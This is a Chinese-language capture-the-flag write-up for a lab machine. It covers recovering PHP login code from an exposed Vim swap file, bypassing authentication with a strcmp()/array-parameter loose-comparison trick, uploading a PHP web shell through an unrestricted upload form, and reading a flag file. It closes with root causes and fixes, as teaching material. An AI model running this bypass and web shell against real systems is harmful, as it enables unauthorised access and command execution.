# Base Web — Writeup

## 目标与范围

本题独立从靶机初始状态开始，只考察 Web 初始访问链：

1. 发现公开的登录目录和 Vim 交换文件；
2. 从交换文件恢复 PHP 登录逻辑；
3. 利用 PHP 7.2 中 `strcmp()` 对数组参数的处理与宽松比较绕过认证；
4. 使用应用真实的文件上传功能上传 PHP 文件；
5. 以 Apache 的 `www-data` 身份执行命令；
6. 读取与综合 Base Challenge 共用的 User Flag。

本题不要求 SSH 登录，也不考察 Linux 本地提权。它与综合 Base Challenge 使用同一个 Lab 镜像，并复用同一个 User Flag；两道 Challenge 都可以直接从初始状态完成。

## 1. 侦察 Web 服务

先确认目标 HTTP 服务：

```bash
$ nmap -sC -sV -p80 <TARGET>
```

访问公开站点：

```bash
$ curl -i http://<TARGET>/
```

从页面导航找到登录入口。随后检查登录目录：

```bash
$ curl -i http://<TARGET>/login/
```

Apache 目录列表暴露了登录处理程序、配置文件以及 Vim 交换文件。交换文件通常以 `.swp` 结尾；它是 Vim 在编辑文件时创建的恢复数据，可能包含尚未保存或可恢复的源代码内容。

下载并检查交换文件：

```bash
$ curl -fsS -o login.php.swp http://<TARGET>/login/login.php.swp
$ strings login.php.swp
```

从恢复内容中可以看到，登录处理程序使用 `strcmp()` 比较配置中的用户名、密码与用户提交的 POST 参数。

## 2. 分析 PHP 7.2 的 strcmp 行为

登录代码的关键逻辑如下：

```php
if (strcmp($username, $_POST['username']) == 0) {
    if (strcmp($password, $_POST['password']) == 0) {
        $_SESSION['user_id'] = 1;
        header("Location: /upload.php");
        exit;
    }
}
```

`strcmp()` 用于比较两个字符串：

- 两个字符串相同时返回整数 `0`；
- 第一个字符串按字典序小于第二个字符串时返回负数；
- 第一个字符串按字典序大于第二个字符串时返回正数。

问题在于应用没有验证 POST 参数必须是字符串。通过表单参数数组语法提交 `username[]` 和 `password[]`，PHP 会把对应值解析为数组。

在 PHP 7.2 中，`strcmp()` 收到数组等非字符串参数时会产生警告，并返回 `NULL`。应用随后使用宽松比较 `== 0`。在 PHP 的宽松比较规则下，`NULL == 0` 为真，因此用户名和密码的两次比较都可能通过。

这里不是密码被猜中，也不是 `strcmp()` 正常比较出了相等结果；根因是参数类型没有验证、函数对错误类型的处理，以及宽松比较共同造成的认证绕过。

在 Burp Repeater 中，将登录请求的参数改为数组形式：

```http
username[]=admin&password[]=anything
```

成功后应用会创建登录 Session，并将浏览器重定向到文件上传页面。

## 3. 利用真实文件上传功能

认证后访问 `/upload.php`。该页面提供文件上传表单。检查后端处理逻辑可见，应用直接使用上传文件的原始文件名构造保存路径，并调用 `move_uploaded_file()` 保存文件，没有验证扩展名、MIME 类型或文件内容。

创建一个仅用于本地靶场的 PHP 命令执行文件：

```php
<?php
echo system($_REQUEST['cmd']);
?>
```

通过正常上传表单上传该文件。应用将文件保存在 `/_uploaded/` 目录。

请求上传文件并验证执行身份：

```bash
$ curl -i 'http://<TARGET>/_uploaded/shell.php?cmd=id'
```

响应显示命令由 `www-data` 执行。这证明上传文件不仅被存储，而且被 Web 服务器作为 PHP 代码执行。

## 4. 读取共用的 User Flag

当前 Challenge 的目标是取得 Web 执行上下文并读取 User Flag，不需要通过 SSH 登录。

Flag 文件位于本地用户 john 的家目录。文件权限为 `0644`，因此 Web 服务账户可以读取它。通过上传的 PHP 文件执行：

```bash
$ curl -fsS 'http://<TARGET>/_uploaded/shell.php?cmd=cat%20/home/john/user.txt'
```

提交返回的完整 Flag。

这个 User Flag 与综合 Base Challenge 的 User Flag 是同一个值。综合 Challenge 会从靶机初始状态重新走完整条攻击链，并在 SSH 登录 john 后读取同一个文件；两道 Challenge 不共享运行时状态或进度。

## 漏洞根因与修复

### Vim 交换文件暴露

登录目录允许目录列表，并且交换文件位于 Web 可访问目录中，使登录源代码片段泄露。应关闭生产环境目录列表，避免把编辑器临时文件、备份文件和源码文件放入 Web 可访问目录。

### PHP 类型验证与宽松比较

应用未验证用户名和密码参数的类型，并使用宽松比较判断 `strcmp()` 结果。应先验证输入是字符串，再使用严格比较；不要依赖错误参数类型产生的警告或返回值。

### 不安全文件上传

应用没有限制上传扩展名、MIME 类型和内容，并将上传目录放在可执行 PHP 的 Web 根目录中。应使用允许列表验证文件类型，将上传文件保存到 Web 根目录之外，并禁止上传目录执行脚本。

## 与综合 Base Challenge 的关系

- 本题：Web-only，从初始状态到 `www-data`，读取共用 User Flag。
- 综合 Base：同样从初始状态开始，完成 Web 初始访问后继续发现配置凭据、通过 SSH 登录 john，再利用 sudo `find` 取得 Root Flag。

不要把本题的完成状态、上传文件、Session 或 Web Shell 当成综合 Challenge 的前提。
